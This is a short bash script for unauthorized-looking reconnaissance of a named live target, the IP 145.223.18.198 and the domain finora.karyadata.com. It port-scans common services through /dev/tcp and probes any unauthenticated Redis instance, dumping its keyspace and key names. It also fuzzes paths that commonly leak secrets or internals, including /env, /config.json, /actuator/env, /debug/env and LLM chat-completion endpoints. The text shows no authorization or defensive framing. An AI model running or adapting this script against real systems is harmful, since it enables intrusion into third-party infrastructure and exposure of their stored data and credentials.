#!/bin/bash
set +e
IP=145.223.18.198
echo "=== quick ports"
for p in 22 80 443 3000 5432 6379 8000 8003 8080 8443 9000 9090 9200 27017 5000 4000 10000 3306 11211 2222 21 25 587 2083; do
  timeout 2 bash -c "echo >/dev/tcp/$IP/$p" 2>/dev/null && echo "OPEN $p"
done
echo "=== redis probe"
sudo apt-get -qq install -y redis-tools >/dev/null 2>&1
for p in 6379 6380; do timeout 2 bash -c "echo >/dev/tcp/$IP/$p" 2>/dev/null && { redis-cli -h $IP -p $p -t 4 ping; redis-cli -h $IP -p $p -t 4 info keyspace; redis-cli -h $IP -p $p -t 4 --scan --count 300 2>/dev/null | head -80; }; done
echo "=== web fuzz 443"
for p in /admin /api /api/v1 /api/v2 /metrics /debug /healthz /status /config.json /agents /assistant /chat /vanna /favicon.ico /robots.txt /nginx_status /api/docs /api/openapi.json /docs /redoc; do
  C=$(curl -sk -m 6 -o /tmp/fb -w '%{http_code} %{size_download}' "https://finora.karyadata.com$p"); echo "$p :: $C :: $(head -c 60 /tmp/fb | tr '\n' ' ')"
done
echo "=== web fuzz 8003"
for p in / /docs /openapi.json /api /api/v1 /metrics /debug /health /admin /status /config /env /v1/chat/completions /chat/completions /models /api/config /api/env /debug/env /actuator /actuator/env; do
  C=$(curl -sk -m 6 -o /tmp/fb -w '%{http_code} %{size_download}' "https://145.223.18.198:8003$p"); echo "$p :: $C :: $(head -c 80 /tmp/fb | tr '\n' ' ')"
done
echo "=== index html"
curl -sk -m 10 "https://finora.karyadata.com/" | head -c 2500
